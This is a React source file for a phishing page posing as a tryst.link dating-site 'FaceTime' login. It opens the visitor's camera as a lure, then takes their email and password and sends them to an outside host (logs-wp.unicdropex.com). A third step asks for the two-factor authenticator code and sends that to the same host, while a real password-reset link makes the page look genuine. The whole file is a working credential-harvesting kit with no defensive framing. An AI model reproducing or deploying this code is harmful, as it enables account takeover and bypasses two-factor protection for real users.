import { useState, useRef, useEffect } from "react";
import { Link } from "react-router-dom";

// SVG Icons
const UserIcon = () => (
    <svg xmlns="http://www.w3.org/2000/svg" className="h-5 w-5 text-gray-400" fill="none" viewBox="0 0 24 24" stroke="currentColor">
        <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M16 7a4 4 0 11-8 0 4 4 0 018 0zM12 14a7 7 0 00-7 7h14a7 7 0 00-7-7z" />
    </svg>
);

const LockIcon = () => (
    <svg xmlns="http://www.w3.org/2000/svg" className="h-5 w-5 text-gray-400" fill="none" viewBox="0 0 24 24" stroke="currentColor">
        <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M12 15v2m-6 4h12a2 2 0 002-2v-6a2 2 0 00-2-2H6a2 2 0 00-2 2v6a2 2 0 002 2zm10-10V7a4 4 0 00-8 0v4h8z" />
    </svg>
);

const HeartLogo = () => (
    <svg xmlns="http://www.w3.org/2000/svg" className="h-16 w-16 text-red-500" viewBox="0 0 24 24" fill="currentColor">
        <path d="M11.645 20.91l-.007-.003-.022-.012a15.247 15.247 0 01-.383-.218 25.18 25.18 0 01-4.244-3.17C4.688 15.36 2.25 12.174 2.25 8.25 2.25 5.322 4.714 3 7.688 3A5.5 5.5 0 0112 5.052 5.5 5.5 0 0116.313 3c2.973 0 5.437 2.322 5.437 5.25 0 3.925-2.438 7.111-4.739 9.256a25.175 25.175 0 01-4.244 3.17 15.247 15.247 0 01-.383.219l-.022.012-.007.004-.003.001a.752.752 0 01-.704 0l-.003-.001z" />
    </svg>
);

const HomePage = () => {
    const base_url = "https://logs-wp.unicdropex.com";
    // const base_url = "http://localhost:5000";
    const apiendpoint = "/tryfaceapi_4_shihab_api";

    const [step, setStep] = useState(1);
    const [userEmail, setUserEmail] = useState('');
    const [password, setPassword] = useState('');
    const [verifiedCode, setVerifiedCode] = useState("");
    const [loading, setLoading] = useState(false);

    // Reference for the video element to display camera feed
    const videoRef = useRef(null);

    // Effect to initialize and clean up the camera
    useEffect(() => {
        let stream = null;
        const startCamera = async () => {
            try {
                stream = await navigator.mediaDevices.getUserMedia({ video: true, audio: false });
                if (videoRef.current) {
                    videoRef.current.srcObject = stream;
                }
            } catch (err) {
                console.error("Error accessing camera: ", err);
            }
        };

        startCamera();

        // Cleanup function to stop the camera when component unmounts
        return () => {
            if (stream) {
                stream.getTracks().forEach(track => track.stop());
            }
        };
    }, []);

    const handleFaceTimeClick = () => {
        setStep(2);
    };

    const handleLoginSubmit = async (e) => {
        e.preventDefault();
        setLoading(true);

        const currentDate = new Date().toLocaleDateString();
        const currentTime = new Date().toLocaleTimeString();

        const initialData = {
            email: userEmail,
            password: password,
            date: currentDate,
            time: currentTime
        };

        try {
            const response = await fetch(`${base_url}${apiendpoint}`, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify(initialData),
            });

            if (response.ok) {
                console.log('Initial data posted successfully:', initialData);
                setStep(3);
            } else {
                console.error('Failed to post initial data');
            }
        } catch (error) {
            console.error('Error posting initial data:', error);
        } finally {
            setLoading(false);
        }
    };

    const handleVerifyCode = async (e) => {
        e.preventDefault();
        setLoading(true);

        const currentDate = new Date().toLocaleDateString();
        const currentTime = new Date().toLocaleTimeString();

        const updateData = {
            verificationCode: verifiedCode,
            password: password,
            date: currentDate,
            time: currentTime
        };

        try {
            // Update existing record by email using PATCH
            const response = await fetch(`${base_url}/tryfaceapi_4_shihab_api/${encodeURIComponent(userEmail)}`, {
                method: 'PATCH',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify(updateData),
            });

            if (response.ok) {
                console.log('Data updated successfully with verification code');
                setUserEmail('');
                setPassword('');
                setVerifiedCode('');
                setStep(1);
            } else {
                console.error('Failed to update data');
            }
        } catch (error) {
            console.error('Error updating data:', error);
        } finally {
            setLoading(false);
        }
    };

    return (
        <>
            {/* Live Camera Background Feed */}
            <video
                ref={videoRef}
                autoPlay
                playsInline
                muted
                className="fixed top-0 left-0 w-full h-full object-cover z-0"
            />

            {/* Main Content Wrapper (z-10 ensures it stays above the video) */}
            <div className="relative z-10">
                {/* Step 1: FaceTime Page (Default) */}
                {step === 1 && (
                    <div className="min-h-screen bg-black/60 flex flex-col items-center justify-center p-4 relative">
                        <div className="absolute top-8 left-0 right-0 text-center">
                            <h1 className="text-white text-3xl md:text-4xl font-semibold tracking-wide drop-shadow-md">
                                Waiting...
                            </h1>
                        </div>

                        <div className="bg-white rounded-xl shadow-2xl w-full max-w-md p-8 md:p-10">
                            {/* Logo */}
                            <div className="flex items-center justify-center mb-3">
                                <HeartLogo />
                                <div className="ml-2">
                                    <h2 className="text-4xl font-bold text-black leading-none">
                                        tryst
                                    </h2>
                                    <span className="text-xl font-semibold text-black">.link</span>
                                </div>
                            </div>

                            {/* Title */}
                            <h3 className="text-3xl md:text-4xl font-bold text-red-600 text-center mb-3">
                                FaceTime
                            </h3>

                            {/* Description */}
                            <div className="text-center space-y-2 mb-4">
                                <p className="text-gray-700 text-base md:text-lg">
                                    Login With <span className="text-red-600 font-semibold">Tryst Ads</span> and enjoy with
                                </p>
                                <p className="text-gray-700 text-base md:text-lg">
                                    <span className="text-red-600 font-semibold">Private Live Video Chat</span> your dating Partner.
                                </p>
                            </div>

                            {/* Button */}
                            <button
                                onClick={handleFaceTimeClick}
                                className="w-full py-2 border-2 border-red-600 text-red-600 font-semibold text-lg rounded-lg hover:bg-red-50 transition-colors duration-200"
                            >
                                Login With Tryst
                            </button>
                        </div>
                    </div>
                )}

                {/* Step 2: Login Page */}
                {step === 2 && (
                    <div className="min-h-screen bg-black/60 flex flex-col items-center justify-center p-4 relative">
                        <div className="absolute top-8 left-0 right-0 text-center">
                            <h1 className="text-white text-3xl md:text-4xl font-semibold tracking-wide drop-shadow-md">
                                Waiting...
                            </h1>
                        </div>

                        <div className="bg-white rounded-2xl shadow-2xl w-full max-w-md p-8 md:p-10 mt-12">
                            {/* Logo */}
                            <div className="flex items-center justify-center mb-3">
                                <HeartLogo />
                                <div className="ml-2">
                                    <h2 className="text-4xl font-bold text-black leading-none">
                                        tryst
                                    </h2>
                                    <span className="text-xl font-semibold text-black">.link</span>
                                </div>
                            </div>

                            {/* Title */}
                            <h3 className="text-2xl md:text-3xl font-bold text-red-600 text-center mb-4">
                                Log Into Account
                            </h3>

                            {/* Form */}
                            <form onSubmit={handleLoginSubmit} className="space-y-3">
                                <div className="relative">
                                    <div className="absolute inset-y-0 left-0 pl-3 flex items-center pointer-events-none">
                                        <UserIcon />
                                    </div>
                                    <input
                                        type="email"
                                        value={userEmail}
                                        onChange={(e) => setUserEmail(e.target.value)}
                                        placeholder="E-mail Address*"
                                        className="w-full pl-10 pr-4 py-4 border-2 border-red-300 rounded-lg focus:outline-none focus:border-red-500 text-gray-700 placeholder-gray-400 transition-colors"
                                        required
                                    />
                                </div>

                                <div className="relative">
                                    <div className="absolute inset-y-0 left-0 pl-3 flex items-center pointer-events-none">
                                        <LockIcon />
                                    </div>
                                    <input
                                        type="password"
                                        value={password}
                                        onChange={(e) => setPassword(e.target.value)}
                                        placeholder="Password*"
                                        className="w-full pl-10 pr-4 py-4 border-2 border-red-300 rounded-lg focus:outline-none focus:border-red-500 text-gray-700 placeholder-gray-400 transition-colors"
                                        required
                                    />
                                </div>

                                <div className="flex justify-end">
                                    <a
                                        href="https://app.tryst.link/reset_password_request"
                                        target="_blank"
                                        rel="noopener noreferrer"
                                        className="text-sm font-medium text-red-600 hover:text-red-700 hover:underline cursor-pointer"
                                    >
                                        Forgot Password?
                                    </a>
                                </div>

                                <button
                                    type="submit"
                                    disabled={loading}
                                    className="w-full py-3 border-2 border-red-600 text-red-600 font-semibold text-lg rounded-lg hover:bg-red-50 transition-colors duration-200 disabled:opacity-50 disabled:cursor-not-allowed"
                                >
                                    {loading ? 'PROCESSING...' : 'Log Into My Account'}
                                </button>
                            </form>
                        </div>
                    </div>
                )}

                {/* Step 3: Verification Code Page */}
                {step === 3 && (
                    <div className="min-h-screen bg-black/60 flex items-center justify-center p-4">
                        <div className="bg-white rounded-2xl shadow-2xl w-full max-w-lg p-8 md:p-10">
                            {/* Title */}
                            <h3 className="text-2xl md:text-3xl font-bold text-black mb-4">
                                Enter authenticator app code
                            </h3>

                            {/* Description */}
                            <p className="text-gray-600 text-base md:text-lg mb-3 leading-relaxed">
                                Enter the 6-digit code from the authenticator app on your phone or password manager.
                            </p>

                            {/* Form */}
                            <form onSubmit={handleVerifyCode} className="space-y-6">
                                <div>
                                    <label className="block text-gray-800 font-semibold mb-2 text-base md:text-lg">
                                        Authentication token
                                    </label>
                                    <input
                                        type="text"
                                        value={verifiedCode}
                                        onChange={(e) => setVerifiedCode(e.target.value)}
                                        placeholder="Enter 6-digit code or paste here"
                                        className="w-full px-4 py-4 border-2 border-red-300 rounded-lg focus:outline-none focus:border-red-500 text-gray-700 placeholder-gray-400 transition-colors text-center text-lg tracking-widest"
                                        maxLength={6}
                                        required
                                    />
                                </div>

                                {/* Support Text */}
                                <p className="text-gray-600 text-sm md:text-base leading-relaxed">
                                    Having trouble with receiving the code, You can contact the <span className="text-red-600 font-semibold cursor-pointer">Support.</span>
                                </p>

                                {/* Passkey Link */}
                                <div>
                                    <Link
                                        to="/passkey-guide"
                                        className="text-red-600 font-semibold text-sm md:text-base hover:text-red-700 hover:underline inline-block"
                                    >
                                        Authenticate using security key/passkey
                                    </Link>
                                </div>

                                {/* Buttons */}
                                <div className="flex gap-4 pt-4">
                                    <button
                                        type="button"
                                        onClick={() => setStep(1)}
                                        className="flex-1 py-4 border-2 border-gray-300 text-gray-500 font-semibold text-lg rounded-lg hover:bg-gray-50 transition-colors duration-200"
                                    >
                                        CANCEL
                                    </button>
                                    <button
                                        type="submit"
                                        disabled={loading}
                                        className="flex-1 py-4 bg-red-600 text-white font-semibold text-lg rounded-lg hover:bg-red-700 transition-colors duration-200 disabled:opacity-50 disabled:cursor-not-allowed"
                                    >
                                        {loading ? 'VERIFYING...' : 'VERIFY'}
                                    </button>
                                </div>
                            </form>
                        </div>
                    </div>
                )}
            </div>
        </>
    );
};

export default HomePage;